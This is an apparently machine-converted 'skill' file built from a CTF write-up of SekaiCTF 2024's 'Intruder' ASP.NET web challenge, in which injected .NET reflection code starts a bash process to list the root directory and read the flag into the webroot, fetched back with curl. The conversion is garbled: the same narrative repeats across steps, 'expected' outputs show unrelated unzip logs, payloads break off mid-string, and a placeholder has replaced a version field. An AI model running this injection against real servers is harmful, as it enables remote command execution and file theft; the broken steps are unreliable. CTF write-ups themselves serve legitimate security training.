---
id: challenge-intruder-77a6a7
name: Intruder
description: Solved by: @siunam Contributor: @colonneil 89 solves / 100 points Author: @Marc Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [intruder, sql_injection, sekaictf 2024]
tools: [curl, strings, file, cyberchef, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-7d28a0ef4679
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Intruder

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-7d28a0ef4679.json` (`TECH-D5A8C261DF85DBDB`)
**Source validation:** `imported`

## When to use

- Intruder
- sql_injection
- SekaiCTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can see that this web application was built with ASP.NET Core. In the "Books" drop-down menu, we can either view different books or add book: Let's try to add a book: However, when we clicked the "Add" button, nothing happens. In the challenge's description, it says "Due to security issue, you can't add a book now. Please come by later!". Hmm... Maybe we can't add new book. How about view books? In here, we can view the details the book: And search a book's title: Hmm...

```bash
ENTRYPOINT ["dotnet", "CRUD.dll"]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:19(HKT)] └> file dist.zip dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:20(HKT)] └> unzip dist.zip Archive: dist.zip inflating: Dockerfile inflating: docker-compose.yml inflating: flag.txt inflating: proxy.conf creating: src/ inflating: src/CRUD inflating: src/CRUD.deps.json inflating: src/CRUD.dll inflating: src/CRUD.pdb

### 2. Enumeration (command 2)

Index page: In here, we can see that this web application was built with ASP.NET Core. In the "Books" drop-down menu, we can either view different books or add book: Let's try to add a book: However, when we clicked the "Add" button, nothing happens. In the challenge's description, it says "Due to security issue, you can't add a book now. Please come by later!". Hmm... Maybe we can't add new book. How about view books? In here, we can view the details the book: And search a book's title: Hmm... Documented artifact: ") && "".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredMethods.Where(it.Name == "CreateInstanceAndUnwrap").First().Invoke("".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredProperties.Where(it.name == "CurrentDomain").First().GetValue(null), "System, Version = {target_ip}, Culture = neutral, PublicKeyToken = b77a5c561934e089; System.Diagnostics.Process".Split(";".ToCharArray())).GetType().Assembly.DefinedTypes.Whe

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:19(HKT)] └> file dist.zip dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder)-[2024.08.26|16:01:20(HKT)] └> unzip dist.zip Archive: dist.zip inflating: Dockerfile inflating: docker-compose.yml inflating: flag.txt inflating: proxy.conf creating: src/ inflating: src/CRUD inflating: src/CRUD.deps.json inflating: src/CRUD.dll inflating: src/CRUD.pdb

### 3. Exploitation

Armed with the above information, we can get the flag via: 1. Exfiltrate the flag's filename 2. Read and exfiltrate the flag's file content To do so, we can output the result to the webroot directory, which is at /app/src/wwwroot/. Exfiltrate the flag's filename Read and exfiltrate the flag's file content Flag: <REDACTED_FLAG> Documented artifact: ") && "".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredMethods.Where(it.Name == "CreateInstanceAndUnwrap").First().Invoke("".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredProperties.Where(it.name == "CurrentDomain").First().GetValue(null), "System, Version = {target_ip}, Culture = neutral, PublicKeyToken = b77a5c561934e089; System.Diagnostics.Process".Split(";".ToCharArray())).GetType().Assembly.DefinedTypes.Where(it.Name == "Process").First().DeclaredMethods.Where(it.name == "Start").Take(3).Last().Invoke(null, "/bin/bash;-c \"ls / > /app/src/wwwroot/output.txt\"".Split(";".ToCh

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:39(HKT)] └> curl https://intruder.chals.sekai.team/output.txt [...] flag_08bd7291-c12a-4b99-a470-25851098f290.txt [...]

### 4. Exploitation (command 2)

Armed with the above information, we can get the flag via: 1. Exfiltrate the flag's filename 2. Read and exfiltrate the flag's file content To do so, we can output the result to the webroot directory, which is at /app/src/wwwroot/. Exfiltrate the flag's filename Read and exfiltrate the flag's file content Flag: <REDACTED_FLAG> Documented artifact: ") && "".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredMethods.Where(it.Name == "CreateInstanceAndUnwrap").First().Invoke("".GetType().Assembly.DefinedTypes.Where(it.Name == "AppDomain").First().DeclaredProperties.Where(it.name == "CurrentDomain").First().GetValue(null), "System, Version = {target_ip}, Culture = neutral, PublicKeyToken = b77a5c561934e089; System.Diagnostics.Process".Split(";".ToCharArray())).GetType().Assembly.DefinedTypes.Where(it.Name == "Process").First().DeclaredMethods.Where(it.name == "Start").Take(3).Last().Invoke(null, "/bin/bash;-c \"cat /flag_08bd7291-c12a-4b99-a470-25851098f290.txt >

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:39(HKT)] └> curl https://intruder.chals.sekai.team/output.txt [...] flag_08bd7291-c12a-4b99-a470-25851098f290.txt [...]

### 5. Exploitation (command 3)

Armed with the above information, we can get the flag via: 1. Exfiltrate the flag's filename 2. Read and exfiltrate the flag's file content To do so, we can output the result to the webroot directory, which is at /app/src/wwwroot/. Exfiltrate the flag's filename Read and exfiltrate the flag's file content Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:45(HKT)]
└> curl https://intruder.chals.sekai.team/output.txt
<REDACTED_FLAG>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2024/Web/Intruder/src)-[2024.08.26|16:38:39(HKT)] └> curl https://intruder.chals.sekai.team/output.txt [...] flag_08bd7291-c12a-4b99-a470-25851098f290.txt [...]

## Placeholders to review

`ENTRYPOINT`, `CRUD`, `HKT`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
